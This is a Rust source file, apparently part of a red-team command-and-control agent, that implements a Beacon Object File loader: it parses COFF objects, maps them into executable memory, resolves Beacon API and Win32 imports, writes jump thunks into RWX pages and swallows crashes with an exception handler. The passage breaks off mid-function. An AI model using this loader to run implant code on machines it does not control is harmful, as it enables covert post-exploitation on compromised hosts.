//! COFF/BOF (Beacon Object File) loader for inline execution.
//!
//! On Windows this module parses a COFF object file, maps its sections into
//! executable memory, resolves external imports (Beacon API functions and
//! dynamic DLL exports), applies relocations, and invokes the designated
//! entry point.
//!
//! On non-Windows targets the loader returns an error immediately — BOF
//! execution is only meaningful on a Windows host.

use std::sync::atomic::AtomicBool;
use std::sync::{Arc, Mutex};

use red_cell_common::transport::kcp::KcpSession;
use tracing::warn;

#[cfg(windows)]
use crate::beacon_api::resolve_beacon_api;
#[cfg(windows)]
use crate::bof_context::BOF_OUTPUT_TLS;

// Re-export all public types so existing callers need no changes.
pub use crate::bof_context::{
    BOF_CALLBACK_CHUNK, BOF_CALLBACK_ERROR, BOF_CALLBACK_OUTPUT, BOF_COULD_NOT_RUN, BOF_EXCEPTION,
    BOF_RAN_OK, BOF_SYMBOL_NOT_FOUND, BofCallback, BofChunkSink, BofContext, BofOutputQueue,
    BofResult, DataParser, bof_stop_requested, clear_bof_chunk_sink, clear_bof_context,
    clear_bof_stop_flag, new_bof_output_queue, set_bof_chunk_sink, set_bof_context,
    set_bof_stop_flag,
};

// ─── Win32 export resolution cache (Windows) ──────────────────────────────
//
// BOF 同一份目标文件会被反复执行（内置截图/文件/进程类命令每次请求都会走一遍
// 加载器）。外部符号解析原本每次都要重新做 GetModuleHandleA / LoadLibraryA /
// GetProcAddress，且为每个符号分配 C 字符串；这里做进程级缓存，正结果复用、
// 缺失结果不缓存（允许后续 DLL 加载后再解析）。

/// 进程级 Win32 导出地址缓存：key 为符号类别 + 名称，value 为解析出的函数地址。
#[cfg(windows)]
fn win32_export_cache() -> &'static Mutex<std::collections::HashMap<String, u64>> {
    static CACHE: std::sync::OnceLock<Mutex<std::collections::HashMap<String, u64>>> =
        std::sync::OnceLock::new();
    CACHE.get_or_init(|| Mutex::new(std::collections::HashMap::new()))
}

/// 先查缓存；未命中时执行 `resolve` 并缓存正结果。
#[cfg(windows)]
fn resolve_win32_export_cached<F>(key: String, resolve: F) -> Option<u64>
where
    F: FnOnce() -> Option<u64>,
{
    if let Ok(cache) = win32_export_cache().lock()
        && let Some(&addr) = cache.get(&key)
    {
        return Some(addr);
    }
    let addr = resolve()?;
    if let Ok(mut cache) = win32_export_cache().lock() {
        cache.insert(key, addr);
    }
    Some(addr)
}

// ─── VEH for BOF crash diagnostics (Windows) ──────────────────────────────
//
// Rust's catch_unwind CANNOT catch Windows hardware exceptions (access
// violations, etc.) on the gnu target.  A Vectored Exception Handler fires
// before the process terminates, giving us the exception code, faulting
// address, and (for AVs) the read/write/execute flag and target address.
//
// The handler stores details in atomics (safe inside an exception handler —
// no locks) and writes directly to stderr (no tracing mutex reentrancy risk).
// It returns EXCEPTION_CONTINUE_EXECUTION to suppress the exception so the
// process survives — critical for batch BOF testing where one crashing BOF
// must not kill the agent.

#[cfg(windows)]
#[allow(unsafe_code)]
mod crash_veh {
    use std::sync::atomic::{AtomicI32, AtomicU64, Ordering};

    pub(crate) static EXCEPTION_CODE: AtomicI32 = AtomicI32::new(0);
    pub(crate) static EXCEPTION_ADDR: AtomicU64 = AtomicU64::new(0);
    // For access violations: ExceptionInformation[0] = op, [1] = faulting VA
    pub(crate) static EXCEPTION_OP: AtomicU64 = AtomicU64::new(u64::MAX);
    pub(crate) static EXCEPTION_FAULT_VA: AtomicU64 = AtomicU64::new(0);
    /// 同一次 BOF 执行里已经「吞掉」的访问违例次数。
    ///
    /// 加载器靠「把 RIP +1 再继续执行」避免死循环，但这招只对读/写空指针
    /// 有效：一旦执行流跳进不可执行页（典型是重定位把未解析的外部符号补成 0），
    /// 每 +1 字节都会再触发一次同类异常，形成每 CPU 周期一次的无限刷屏。
    /// 超过上限就放行异常，让线程按正常未处理异常终止——测试里立刻看到失败，
    /// 而不是整个进程卡死。
    pub(crate) static FAULT_COUNT: AtomicU64 = AtomicU64::new(0);
    /// 单次 BOF 执行最多吞掉的访问违例次数（首次真实崩溃 + 少量连锁）。
    const MAX_HANDLED_FAULTS: u64 = 64;

    /// Clear globals before each BOF execution.
    pub(crate) fn reset() {
        EXCEPTION_CODE.store(0, Ordering::SeqCst);
        EXCEPTION_ADDR.store(0, Ordering::SeqCst);
        EXCEPTION_OP.store(u64::MAX, Ordering::SeqCst);
        EXCEPTION_FAULT_VA.store(0, Ordering::SeqCst);
        FAULT_COUNT.store(0, Ordering::SeqCst);
    }

    /// True if the VEH recorded an exception during the last execution.
    pub(crate) fn occurred() -> bool {
        EXCEPTION_CODE.load(Ordering::SeqCst) != 0
    }

    pub(crate) unsafe extern "system" fn handler(
        exception_info: *mut windows_sys::Win32::System::Diagnostics::Debug::EXCEPTION_POINTERS,
    ) -> i32 {
        if exception_info.is_null() {
            return 0; // EXCEPTION_CONTINUE_SEARCH
        }
        let ep = unsafe { &mut *exception_info };
        if ep.ExceptionRecord.is_null() {
            return 0;
        }
        let rec = unsafe { &*ep.ExceptionRecord };
        let code = rec.ExceptionCode;
        let addr = rec.ExceptionAddress as u64;

        EXCEPTION_CODE.store(code, Ordering::SeqCst);
        EXCEPTION_ADDR.store(addr, Ordering::SeqCst);

        let code_u = code as u32;
        let mut detail = String::new();
        if code_u == 0xC0000005 && rec.NumberParameters >= 2 {
            let op = rec.ExceptionInformation[0] as u64;
            let fa = rec.ExceptionInformation[1] as u64;
            EXCEPTION_OP.store(op, Ordering::SeqCst);
            EXCEPTION_FAULT_VA.store(fa, Ordering::SeqCst);
            let op_s = match op {
                0 => "read",
                1 => "write",
                8 => "execute",
                _ => "?",
            };
            detail = format!(" type={} target=0x{:016X}", op_s, fa);
        }

        let fault_no = FAULT_COUNT.fetch_add(1, Ordering::SeqCst) + 1;
        if fault_no > MAX_HANDLED_FAULTS {
            // 已经在坏地址上连锁炸穿上限：不再吞异常，交回系统按正常崩溃处理。
            if fault_no == MAX_HANDLED_FAULTS + 1 {
                eprintln!("BOF_CRASH_VEH: 连续 {} 次访问违例，放弃吞异常", MAX_HANDLED_FAULTS);
            }
            return 0; // EXCEPTION_CONTINUE_SEARCH
        }
        eprintln!("BOF_CRASH_VEH: code=0x{:08X} fault_addr=0x{:016X}{}", code_u, addr, detail);

        // Only handle ACCESS_VIOLATION (0xC0000005). For all other exceptions,
        // return CONTINUE_SEARCH.
        if code_u != 0xC0000005 {
            return 0; // EXCEPTION_CONTINUE_SEARCH
        }

        // Suppress the AV and skip the faulting instruction to prevent an
        // infinite loop (CONTINUE_EXECUTION alone re-runs the faulting
        // instruction, which triggers the same AV again). We advance RIP by
        // a conservative amount (1 byte for most x86 instructions is wrong,
        // but for NULL-read crashes the BOF code is already in an undefined
        // state — the goal is just to break out of the loop and let the BOF
        // function return with garbage, keeping the agent alive).
        if !ep.ContextRecord.is_null() {
            let ctx = unsafe { &mut *ep.ContextRecord };
            // For NULL-target reads/writes, set the destination register to
            // 0 (NULL) and advance RIP by a small amount. This is a
            // best-effort recovery — the BOF's logic may be corrupted, but
            // the process will survive and eventually return from the BOF.
            // Skip 1 byte — just enough to avoid re-executing the exact
            // same instruction. The x86 decoder will find the next
            // instruction boundary eventually.
            ctx.Rax = 0; // Clear RAX (common return value register)
            ctx.Rip = ctx.Rip.wrapping_add(1); // Skip 1 byte
        }

        -1 // EXCEPTION_CONTINUE_EXECUTION
    }
}

// ─── Windows implementation ─────────────────────────────────────────────────

/// Execute a BOF (COFF object file) with the given entry function and arguments.
///
/// # Arguments
///
/// * `function_name` — Exported function to call (e.g. `"go"`).
/// * `object_data` — Raw COFF object file bytes.
/// * `arg_data` — Packed argument buffer for the BOF.
/// * `_threaded` — Whether to run in a dedicated thread (currently ignored;
///   all executions are synchronous).
///
/// Returns a [`BofResult`] containing one or more callbacks describing the
/// outcome.
#[cfg(windows)]
#[allow(unsafe_code)]
pub fn coffee_execute(
    function_name: &str,
    object_data: &[u8],
    arg_data: &[u8],
    _threaded: bool,
) -> BofResult {
    use std::collections::HashMap;

    // ── COFF structures ─────────────────────────────────────────────────

    const IMAGE_FILE_MACHINE_AMD64: u16 = 0x8664;
    const IMAGE_REL_AMD64_ADDR64: u16 = 1;
    const IMAGE_REL_AMD64_ADDR32NB: u16 = 3;
    const IMAGE_REL_AMD64_REL32: u16 = 4;

    const IMAGE_SCN_CNT_CODE: u32 = 0x0000_0020;
    const IMAGE_SCN_MEM_EXECUTE: u32 = 0x2000_0000;
    const IMAGE_SCN_MEM_WRITE: u32 = 0x8000_0000;

    const COFF_HEADER_SIZE: usize = 20;
    const SECTION_HEADER_SIZE: usize = 40;
    const SYMBOL_SIZE: usize = 18;

    #[repr(C)]
    #[derive(Debug, Clone, Copy)]
    struct CoffHeader {
        machine: u16,
        number_of_sections: u16,
        time_date_stamp: u32,
        pointer_to_symbol_table: u32,
        number_of_symbols: u32,
        size_of_optional_header: u16,
        characteristics: u16,
    }

    #[repr(C)]
    #[derive(Debug, Clone, Copy)]
    struct SectionHeader {
        name: [u8; 8],
        virtual_size: u32,
        virtual_address: u32,
        size_of_raw_data: u32,
        pointer_to_raw_data: u32,
        pointer_to_relocations: u32,
        _pointer_to_linenumbers: u32,
        number_of_relocations: u16,
        _number_of_linenumbers: u16,
        characteristics: u32,
    }

    #[repr(C)]
    #[derive(Debug, Clone, Copy)]
    struct CoffRelocation {
        virtual_address: u32,
        symbol_table_index: u32,
        reloc_type: u16,
    }

    fn read_u16_le(data: &[u8], offset: usize) -> u16 {
        u16::from_le_bytes([data[offset], data[offset + 1]])
    }

    fn read_u32_le(data: &[u8], offset: usize) -> u32 {
        u32::from_le_bytes([data[offset], data[offset + 1], data[offset + 2], data[offset + 3]])
    }

    /// Read a little-endian i32 from mapped section memory (for relocation addends).
    unsafe fn ptr_read_i32(addr: *mut u8) -> i32 {
        unsafe { i32::from_le_bytes([*addr, *addr.add(1), *addr.add(2), *addr.add(3)]) }
    }

    // ── Parse COFF header ───────────────────────────────────────────────

    if object_data.len() < COFF_HEADER_SIZE {
        return BofResult {
            callbacks: vec![BofCallback {
                callback_type: BOF_COULD_NOT_RUN,
                payload: Vec::new(),
                request_id: 0,
            }],
        };
    }

    let header = CoffHeader {
        machine: read_u16_le(object_data, 0),
        number_of_sections: read_u16_le(object_data, 2),
        time_date_stamp: read_u32_le(object_data, 4),
        pointer_to_symbol_table: read_u32_le(object_data, 8),
        number_of_symbols: read_u32_le(object_data, 12),
        size_of_optional_header: read_u16_le(object_data, 16),
        characteristics: read_u16_le(object_data, 18),
    };

    if header.machine != IMAGE_FILE_MACHINE_AMD64 {
        warn!(machine = header.machine, "BOF: unsupported COFF machine type");
        return BofResult {
            callbacks: vec![BofCallback {
                callback_type: BOF_COULD_NOT_RUN,
                payload: Vec::new(),
                request_id: 0,
            }],
        };
    }

    tracing::info!(
        sections = header.number_of_sections,
        symbols = header.number_of_symbols,
        obj_size = object_data.len(),
        "BOF: COFF header parsed"
    );

    let num_sections = header.number_of_sections as usize;
    let sec_table_offset = COFF_HEADER_SIZE + header.size_of_optional_header as usize;
    let sym_table_offset = header.pointer_to_symbol_table as usize;
    let num_symbols = header.number_of_symbols as usize;

    // 阶段计时起点：用于 debug 日志区分解析 / 导入解析 / 重定位 / 执行耗时。
    let started = std::time::Instant::now();

    // ── Parse section headers ───────────────────────────────────────────

    let mut sections = Vec::with_capacity(num_sections);
    for i in 0..num_sections {
        let off = sec_table_offset + i * SECTION_HEADER_SIZE;
        if off + SECTION_HEADER_SIZE > object_data.len() {
            return BofResult {
                callbacks: vec![BofCallback {
                    callback_type: BOF_COULD_NOT_RUN,
                    payload: Vec::new(),
                    request_id: 0,
                }],
            };
        }

        let mut name = [0u8; 8];
        name.copy_from_slice(&object_data[off..off + 8]);
        sections.push(SectionHeader {
            name,
            virtual_size: read_u32_le(object_data, off + 8),
            virtual_address: read_u32_le(object_data, off + 12),
            size_of_raw_data: read_u32_le(object_data, off + 16),
            pointer_to_raw_data: read_u32_le(object_data, off + 20),
            pointer_to_relocations: read_u32_le(object_data, off + 24),
            _pointer_to_linenumbers: read_u32_le(object_data, off + 28),
            number_of_relocations: read_u16_le(object_data, off + 32),
            _number_of_linenumbers: read_u16_le(object_data, off + 34),
            characteristics: read_u32_le(object_data, off + 36),
        });
    }

    // ── Read string table ───────────────────────────────────────────────

    let str_table_offset = sym_table_offset + num_symbols * SYMBOL_SIZE;
    let get_symbol_name = |sym_offset: usize| -> String {
        let name_bytes = &object_data[sym_offset..sym_offset + 8];
        let first_four = read_u32_le(name_bytes, 0);
        if first_four == 0 {
            // Long name — offset into string table
            let str_off = read_u32_le(name_bytes, 4) as usize;
            let start = str_table_offset + str_off;
            if start < object_data.len() {
                let end = object_data[start..]
                    .iter()
                    .position(|&b| b == 0)
                    .map_or(object_data.len(), |p| start + p);
                String::from_utf8_lossy(&object_data[start..end]).to_string()
            } else {
                String::new()
            }
        } else {
            // Short name — inline in 8-byte field
            let end = name_bytes.iter().position(|&b| b == 0).unwrap_or(8);
            String::from_utf8_lossy(&name_bytes[..end]).to_string()
        }
    };

    /// 不分配 String 判断符号名是否等于 `expected`（短名内联 / 长名走字符串表）。
    fn symbol_name_equals(
        object_data: &[u8],
        sym_offset: usize,
        str_table_offset: usize,
        expected: &str,
    ) -> bool {
        if sym_offset + 8 > object_data.len() {
            return false;
        }
        let name_bytes = &object_data[sym_offset..sym_offset + 8];
        let expected_bytes = expected.as_bytes();
        if read_u32_le(name_bytes, 0) == 0 {
            let str_off = read_u32_le(name_bytes, 4) as usize;
            let Some(start) = str_table_offset.checked_add(str_off) else {
                return false;
            };
            if start >= object_data.len() {
                return false;
            }
            let end = object_data[start..]
                .iter()
                .position(|&b| b == 0)
                .map_or(object_data.len(), |p| start + p);
            &object_data[start..end] == expected_bytes
        } else {
            let end = name_bytes.iter().position(|&b| b == 0).unwrap_or(8);
            &name_bytes[..end] == expected_bytes
        }
    }

    // ── Allocate memory for sections ────────────────────────────────────

    // 所有节合并到一块连续分配里：节间按 4KB 页对齐，只需一次 VirtualAlloc /
    // VirtualFree，也比逐节申请更不容易碎片化；节间距离天然在 ±2GB 内，
    // REL32 重定位与近跳板可达性不再依赖多次分配的就近性。
    const SECTION_PAGE_SIZE: usize = 4096;

    let mut section_sizes: Vec<usize> = Vec::with_capacity(num_sections);
    let mut total_section_bytes: usize = 0;
    for sec in &sections {
        let size = std::cmp::max(sec.size_of_raw_data, sec.virtual_size) as usize;
        let aligned = if size == 0 {
            0
        } else {
            let Some(aligned) = size
                .checked_add(SECTION_PAGE_SIZE - 1)
                .map(|value| value & !(SECTION_PAGE_SIZE - 1))
            else {
                return BofResult {
                    callbacks: vec![BofCallback {
                        callback_type: BOF_COULD_NOT_RUN,
                        payload: Vec::new(),
                        request_id: 0,
                    }],
                };
            };
            aligned
        };
        let Some(total) = total_section_bytes.checked_add(aligned) else {
            return BofResult {
                callbacks: vec![BofCallback {
                    callback_type: BOF_COULD_NOT_RUN,
                    payload: Vec::new(),
                    request_id: 0,
                }],
            };
        };
        section_sizes.push(aligned);
        total_section_bytes = total;
    }

    // 申请节映像区域：全空节时不分配，返回空指针由后续逻辑按零基址处理。
    let section_region: *mut u8 = if total_section_bytes == 0 {
        std::ptr::null_mut()
    } else {
        // SAFETY: 只申请可读写内存，大小已做溢出检查；失败返回空指针。
        (unsafe {
            windows_sys::Win32::System::Memory::VirtualAlloc(
                std::ptr::null(),
                total_section_bytes,
                windows_sys::Win32::System::Memory::MEM_COMMIT
                    | windows_sys::Win32::System::Memory::MEM_RESERVE,
                windows_sys::Win32::System::Memory::PAGE_READWRITE,
            )
        }) as *mut u8
    };
    if total_section_bytes > 0 && section_region.is_null() {
        return BofResult {
            callbacks: vec![BofCallback {
                callback_type: BOF_COULD_NOT_RUN,
                payload: Vec::new(),
                request_id: 0,
            }],
        };
    }

    let mut section_bases: Vec<*mut u8> = Vec::with_capacity(num_sections);
    let mut section_offset: usize = 0;
    for (sec, aligned_size) in sections.iter().zip(section_sizes.iter()) {
        if *aligned_size == 0 {
            section_bases.push(std::ptr::null_mut());
            continue;
        }

        // SAFETY: section_offset 按 aligned_size 逐个累加，始终小于
        // total_section_bytes；section_region 非空且按页对齐。
        let base = unsafe { section_region.add(section_offset) };
        section_offset += *aligned_size;

        // Copy section data
        if sec.size_of_raw_data > 0 && sec.pointer_to_raw_data > 0 {
            let src_start = sec.pointer_to_raw_data as usize;
            if let Some(src_end) = src_start.checked_add(sec.size_of_raw_data as usize)
                && src_end <= object_data.len()
            {
                unsafe {
                    std::ptr::copy_nonoverlapping(
                        object_data[src_start..src_end].as_ptr(),
                        base,
                        sec.size_of_raw_data as usize,
                    );
                }
            }
        }

        section_bases.push(base);
    }

    // COFF 没有 PE 头里的 ImageBase 字段：整个 BOF 的「映像」就是这里分配的一组节。
    // 取所有非空节基址的最小值当 __ImageBase —— ADDR32NB（image-relative）重定位与
    // .pdata/.xdata 的 unwind 描述表都以它为原点。
    let image_base: u64 =
        section_bases.iter().filter(|b| !b.is_null()).map(|&b| b as u64).min().unwrap_or(0);

    // ── Build symbol table ──────────────────────────────────────────────

    let mut symbol_values: Vec<u64> = Vec::with_capacity(num_symbols);
    let mut external_symbols: HashMap<usize, String> = HashMap::new();
    let mut entry_point: Option<*const u8> = None;

    let mut sym_idx = 0usize;
    while sym_idx < num_symbols {
        let sym_off = sym_table_offset + sym_idx * SYMBOL_SIZE;
        if sym_off + SYMBOL_SIZE > object_data.len() {
            break;
        }

        let _value = read_u32_le(object_data, sym_off + 8);
        let section_number = read_u16_le(object_data, sym_off + 12) as i16;
        let _sym_type = read_u16_le(object_data, sym_off + 14);
        let storage_class = object_data[sym_off + 16];
        let aux_count = object_data[sym_off + 17] as usize;

        let address = if section_number > 0 {
            let sec_idx = (section_number - 1) as usize;
            if sec_idx < section_bases.len() && !section_bases[sec_idx].is_null() {
                let base = section_bases[sec_idx] as u64;
                base + _value as u64
            } else {
                0
            }
        } else {
            0
        };

        // Storage class 2 = IMAGE_SYM_CLASS_EXTERNAL
        // 只有外部符号需要 String 名称；其余符号直接比较原始字节，避免每个
        // 局部/节符号都分配一次 String。
        if storage_class == 2 && section_number == 0 {
            external_symbols.insert(sym_idx, get_symbol_name(sym_off));
        }

        // Check if this is our entry point
        if section_number > 0
            && symbol_name_equals(object_data, sym_off, str_table_offset, function_name)
        {
            entry_point = Some(address as *const u8);
        }

        symbol_values.push(address);

        // Skip aux symbols
        symbol_values.extend(std::iter::repeat_n(0u64, aux_count));
        sym_idx = sym_idx.saturating_add(aux_count);
        sym_idx += 1;
    }
    let symbols_done = started.elapsed();

    // ── Resolve external imports ────────────────────────────────────────

    tracing::info!(external_count = external_symbols.len(), "BOF: resolving external imports");
    // Log resolved/missing counts after the loop below.
    // BOF output buffer — Beacon API callbacks (BeaconPrintf / BeaconOutput)
    // append to this Vec through the thread-local `BOF_OUTPUT_TLS`.
    let mut bof_output: Vec<u8> = Vec::new();
    let bof_arg_data: *const u8 = arg_data.as_ptr();
    let bof_arg_len: u32 = arg_data.len() as u32;

    // ── 近地址 arena：跳出 rel32 可达范围的两类重定位目标 ──────────────
    //
    // 有两类目标必须落在「调用点 ±2GB」内，否则 32 位位移被截断成垃圾页：
    //   1. `call rel32` 直呼的运行时辅助函数（`__chkstk` / `memcpy`）——用跳板；
    //   2. `call [rip+disp32]` 读的函数指针槽（`__imp_*`）——槽本身。
    // ntdll 地址在 0x7FFE…，系统堆地址也不受控，所以两者都在 BOF 节附近自己分配。
    // 这正是本文件 fs BOF 曾炸在 `0x2380_093A6280` 的根因：`__chkstk` 被直接
    // 重定位到 ntdll，call rel32 截断后跳进非映像页。
    const NEAR_PAGE_SIZE: usize = 4096;
    /// 保守可达半径 1.75GB：给节间散布与 REL32 addend 留余量。
    const REL32_SAFE_REACH: u64 = 0x7000_0000;
    /// Windows 虚拟内存分配粒度 64KB（hint 必须按它对齐）。
    const NEAR_ALLOC_GRANULARITY: u64 = 0x1_0000;
    /// 单条跳板长度：`jmp qword ptr [rip+0]`(6B) + 目标地址(8B)。
    const THUNK_SIZE: usize = 14;

    // 所有非空节基址；新页必须同时对每一个都够得着。
    let anchor_bases: Vec<u64> =
        section_bases.iter().filter(|b| !b.is_null()).map(|&b| b as u64).collect();
    let mut near_pages: Vec<*mut u8> = Vec::new();
    let mut near_cursor: Option<(*mut u8, usize)> = None;

    /// 在 BOF 节附近申请一页 RWX：hint 从映像往外按 1MB 步长双向扫。
    ///
    /// 返回 null 表示 ±1.75GB 内找不到可分配页，调用方按 missing symbol 处理。
    fn alloc_near_page(image_base: u64, anchors: &[u64], pages: &mut Vec<*mut u8>) -> *mut u8 {
        const MAX_HINTS: u64 = 512;
        const SCAN_STEP: u64 = 0x10_0000; // 每轮向外扩 1MB
        let reachable = |addr: u64| anchors.iter().all(|&a| addr.abs_diff(a) < REL32_SAFE_REACH);
        for step in 1..=MAX_HINTS {
            for direction in [1i64, -1] {
                let offset = (step * SCAN_STEP) as i64 * direction;
                let hint = image_base.wrapping_add_signed(offset) & !(NEAR_ALLOC_GRANULARITY - 1);
                if hint == 0 || !reachable(hint) {
                    continue;
                }
                // SAFETY: 只申请内存，地址最终由系统决定；hint 仅表达偏好。
                let page = unsafe {
                    windows_sys::Win32::System::Memory::VirtualAlloc(
                        hint as usize as *const core::ffi::c_void,
                        NEAR_PAGE_SIZE,
                        windows_sys::Win32::System::Memory::MEM_COMMIT
                            | windows_sys::Win32::System::Memory::MEM_RESERVE,
                        windows_sys::Win32::System::Memory::PAGE_EXECUTE_READWRITE,
                    )
                } as *mut u8;
                if !page.is_null() {
                    pages.push(page);
                    return page;
                }
            }
        }
        std::ptr::null_mut()
    }

    /// 从近地址页切一块 16 字节对齐的空间；当前页满了自动续页。
    fn near_alloc(
        image_base: u64,
        anchors: &[u64],
        pages: &mut Vec<*mut u8>,
        cursor: &mut Option<(*mut u8, usize)>,
        size: usize,
    ) -> Option<u64> {
        const SLOT_ALIGN: usize = 16;
        let need = (size + SLOT_ALIGN - 1) & !(SLOT_ALIGN - 1);
        if let Some((page, used)) = *cursor
            && used + need <= NEAR_PAGE_SIZE
        {
            *cursor = Some((page, used + need));
            return Some(page as u64 + used as u64);
        }
        let page = alloc_near_page(image_base, anchors, pages);
        if page.is_null() {
            return None;
        }
        *cursor = Some((page, need));
        Some(page as u64)
    }

    /// 写一条跳板：`jmp qword ptr [rip+0]` + 8 字节目标地址。
    ///
    /// 只改 RIP，不碰通用寄存器和栈；`call` 的返回地址仍留在调用方栈上，
    /// 因此对 `__chkstk`（RAX 传帧大小）与 `memcpy`（RAX 返回目标）都等价直呼。
    fn write_thunk(addr: u64, target: u64) {
        const JMP_QWORD_PTR_RIP: [u8; 6] = [0xFF, 0x25, 0x00, 0x00, 0x00, 0x00];
        // SAFETY: addr 来自 near_alloc，按 16 字节切槽，14 字节必在页内。
        unsafe {
            let dst = addr as usize as *mut u8;
            std::ptr::copy_nonoverlapping(JMP_QWORD_PTR_RIP.as_ptr(), dst, 6);
            std::ptr::copy_nonoverlapping(target.to_le_bytes().as_ptr(), dst.add(6), 8);
        }
    }

    /// 在近地址页写一个指针槽（`call [rip+disp32]` 的落点），返回槽地址。
    fn put_slot(
        image_base: u64,
        anchors: &[u64],
        pages: &mut Vec<*mut u8>,
        cursor: &mut Option<(*mut u8, usize)>,
        value: u64,
    ) -> Option<u64> {
        let addr = near_alloc(image_base, anchors, pages, cursor, 8)?;
        // SAFETY: addr 是刚切出的 8 字节槽，未与其他分配重叠。
        unsafe {
            std::ptr::copy_nonoverlapping(
                value.to_le_bytes().as_ptr(),
                addr as usize as *mut u8,
                8,
            );
        }
        Some(addr)
    }

    let mut resolved_imports: HashMap<usize, u64> = HashMap::new();
    let mut missing_symbols: Vec<String> = Vec::new();

    /// 解析「直接调用」形态的外部符号。
    ///
    /// COFF 里带 `__imp_` 前缀的符号由代码用 `call [rip+disp32]` 读函数指针槽，
    /// 要重定位到槽地址；而不带前缀的外部符号（`__chkstk`、`memcpy` 一类）是
    /// 编译器直接 `call rel32`，必须重定位到函数真实地址。MSVC 不开 CRT 时这两类
    /// 会混在同一个目标文件里，漏掉后者就会把 call 补成 0 地址（本项目的 fs BOF
    /// 就是这么崩的）。ntdll 已导出这几个运行时辅助实现，直接取来用。
    fn resolve_direct_runtime_symbol(name: &str) -> Option<u64> {
        // 白名单只放行语义明确的「裸函数符号」：未知的裸外部数据符号
        // （例如 /GS 的 __security_cookie）必须走 missing symbol，不能猜。
        //
        // ToolHelp 一族必须在这里：`TlHelp32.h` 的声明没有 `WINBASEAPI`，
        // 编译出来是裸外部符号而不是 `__imp_` 导入槽，漏掉会让 proc BOF 在
        // 导入解析阶段直接 missing symbol，整条命令静默回落原生实现。
        const DIRECT_BARE_SYMBOLS: [&str; 14] = [
            // 编译器运行时辅助（MSVC 不开 CRT 时直接 call rel32）。
            "__chkstk",
            "_chkstk",
            "memcpy",
            "memset",
            "memmove",
            "strlen",
            // TlHelp32.h 的进程/模块/线程/堆快照函数（kernel32 导出）。
            "CreateToolhelp32Snapshot",
            "Process32FirstW",
            "Process32NextW",
            "Module32FirstW",
            "Module32NextW",
            "Thread32First",
            "Thread32Next",
            "Heap32ListFirst",
        ];
        if !DIRECT_BARE_SYMBOLS.contains(&name) {
            return None;
        }
        let key = format!("bare:{name}");
        resolve_win32_export_cached(key, || {
            for dll in ["ntdll.dll\0", "kernel32.dll\0"] {
                let module = unsafe {
                    windows_sys::Win32::System::LibraryLoader::GetModuleHandleA(dll.as_ptr())
                };
                if module.is_null() {
                    continue;
                }
                let func_cstr = format!("{name}\0");
                let proc = unsafe {
                    windows_sys::Win32::System::LibraryLoader::GetProcAddress(
                        module,
                        func_cstr.as_ptr(),
                    )
                };
                if let Some(addr) = proc {
                    return Some(addr as usize as u64);
                }
            }
            None
        })
    }

    for (&sym_idx_key, sym_name) in &external_symbols {
        // MSVC 2022+ 会把 __ImageBase 写成外部符号：.pdata/.xdata 的 unwind
        // 描述表、以及访问全局变量时用的 image-relative 寻址都会引用它。
        // 它不是导入函数，不该进函数指针槽，直接解析成上面算出的映像起点。
        if sym_name == "__ImageBase" {
            resolved_imports.insert(sym_idx_key, image_base);
            continue;
        }

        // `__imp_Sl*` 是本项目自己的桥接导出（如 SlJobStopRequested），
        // 名字不以 Beacon 开头，必须走同一张函数指针表，否则会掉进下面的
        // 通用 DLL 导入分支，最终被记为 missing symbol。
        if sym_name.starts_with("__imp_Beacon")
            || sym_name.starts_with("__imp_toWideChar")
            || sym_name.starts_with("__imp_Sl")
        {
            // Beacon API — resolve to a real implementation.
            if let Some(func_addr) = resolve_beacon_api(sym_name) {
                match put_slot(
                    image_base,
                    &anchor_bases,
                    &mut near_pages,
                    &mut near_cursor,
                    func_addr,
                ) {
                    Some(slot_addr) => {
                        resolved_imports.insert(sym_idx_key, slot_addr);
                    }
                    None => missing_symbols.push(sym_name.clone()),
                }
            } else {
                // Unknown Beacon API — warn but don't fail the whole BOF.
                warn!(symbol = %sym_name, "BOF: unimplemented Beacon API, resolving as no-op");
                match put_slot(image_base, &anchor_bases, &mut near_pages, &mut near_cursor, 0) {
                    Some(slot_addr) => {
                        resolved_imports.insert(sym_idx_key, slot_addr);
                    }
                    None => missing_symbols.push(sym_name.clone()),
                }
            }
        } else if let Some(import_name) = sym_name.strip_prefix("__imp_") {
            // strip __imp_
            if let Some(dollar_pos) = import_name.find('$') {
                let dll_name = &import_name[..dollar_pos];
                let func_name = &import_name[dollar_pos + 1..];

                let key = format!("dll:{dll_name}!{func_name}");
                let resolved = resolve_win32_export_cached(key, || {
                    let dll_cstr = format!("{dll_name}\0");
                    let module = unsafe {
                        windows_sys::Win32::System::LibraryLoader::LoadLibraryA(dll_cstr.as_ptr())
                    };
                    if module.is_null() {
                        return None;
                    }
                    let func_cstr = format!("{func_name}\0");
                    let proc = unsafe {
                        windows_sys::Win32::System::LibraryLoader::GetProcAddress(
                            module,
                            func_cstr.as_ptr(),
                        )
                    };
                    proc.map(|addr| addr as usize as u64)
                });
                if let Some(addr) = resolved {
                    match put_slot(
                        image_base,
                        &anchor_bases,
                        &mut near_pages,
                        &mut near_cursor,
                        addr,
                    ) {
                        Some(slot_addr) => {
                            resolved_imports.insert(sym_idx_key, slot_addr);
                        }
                        None => missing_symbols.push(format!("{dll_name}!{func_name}")),
                    }
                } else {
                    missing_symbols.push(format!("{dll_name}!{func_name}"));
                }
            } else {
                // 依次在 ntdll / kernel32 / gdi32 / user32 里按名字查。
                // user32 必须带上：剪贴板（OpenClipboard / GetClipboardData）、窗口、输入类 BOF
                // 都直接 __declspec(dllimport) 了 user32 的导出，漏掉它会让这些 BOF 在
                // 解析导入阶段就以 missing_symbols 失败。
                // gdi32 必须带上：截图 BOF 用 GetDC / CreateDIBSection / BitBlt / SelectObject，
                // 这些导出只在 gdi32，漏掉它截图 BOF 一样在解析阶段就 missing_symbols。
                let key = format!("search:{import_name}");
                let resolved = resolve_win32_export_cached(key, || {
                    for dll in &["ntdll.dll\0", "kernel32.dll\0", "gdi32.dll\0", "user32.dll\0"] {
                        let module = unsafe {
                            windows_sys::Win32::System::LibraryLoader::GetModuleHandleA(
                                dll.as_ptr(),
                            )
                        };
                        if module.is_null() {
                            continue;
                        }
                        let func_cstr = format!("{import_name}\0");
                        let proc = unsafe {
                            windows_sys::Win32::System::LibraryLoader::GetProcAddress(
                                module,
                                func_cstr.as_ptr(),
                            )
                        };
                        if let Some(addr) = proc {
                            return Some(addr as usize as u64);
                        }
                    }
                    None
                });
                if let Some(addr) = resolved {
                    match put_slot(
                        image_base,
                        &anchor_bases,
                        &mut near_pages,
                        &mut near_cursor,
                        addr,
                    ) {
                        Some(slot_addr) => {
                            resolved_imports.insert(sym_idx_key, slot_addr);
                        }
                        None => missing_symbols.push(sym_name.clone()),
                    }
                } else {
